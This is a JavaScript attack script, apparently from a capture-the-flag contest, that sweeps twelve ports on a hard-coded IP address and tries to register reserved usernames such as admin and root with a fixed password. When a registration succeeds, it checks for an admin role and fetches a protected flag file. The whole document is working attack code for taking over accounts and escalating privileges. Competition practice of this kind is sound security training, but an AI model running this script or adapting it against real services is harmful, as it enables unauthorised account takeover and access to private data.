// probe51: 在全部「碎碎念 · 2026」实例上尝试注册预置用户名，看是否有实例未 seed
// 若某实例允许注册 admin/root/... 且 /api/me 的 role 变成 admin → 直接可读 /cos
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32073, 32074, 32078, 32088, 32097];
const NAMES = ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master', 'sys', 'web', 'dns', 'ftp', 'dev', 'www', 'tmp'];
const PWD = 'Passw0rd!';

function b64(s) { return Buffer.from(String(s)).toString('base64'); }

async function tryOne(port, name) {
  const base = `http://${HOST}:${port}`;
  try {
    const r = await fetch(base + '/api/register', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ username: name, password: PWD }),
    });
    const body = await r.text();
    const sc = r.headers.get('set-cookie') || '';
    const sid = (sc.match(/sid=([0-9a-f]+)/) || [])[1];
    if (r.status === 200 && sid) {
      const me = await fetch(base + '/api/me', { headers: { cookie: 'sid=' + sid } });
      const meBody = await me.text();
      const cos = await fetch(base + '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=' + sid } });
      const cosBody = await cos.text();
      const tag = `[REGISTERED] ${port} ${name} => ${meBody} | cos ${cos.status} ${cosBody.slice(0, 80).replace(/\n/g, ' ')}`;
      console.log(tag);
      return { port, name, sid, meBody, cosStatus: cos.status, cosBody };
    } else if (r.status !== 409) {
      console.log(`  ? ${port} ${name} => ${r.status} ${body}`);
    }
    return null;
  } catch (e) {
    console.log(`  err ${port} ${name} ${e.cause?.code || e.name}`);
    return null;
  }
}

const wins = [];
let idx = 0;
const tasks = [];
for (const p of PORTS) for (const n of NAMES) tasks.push([p, n]);

async function worker() {
  while (idx < tasks.length) {
    const [p, n] = tasks[idx++];
    const r = await tryOne(p, n);
    if (r) wins.push(r);
  }
}
await Promise.all(Array.from({ length: 8 }, worker));
console.log('--- wins:', wins.length);
if (wins.length) console.log(JSON.stringify(wins, null, 2));
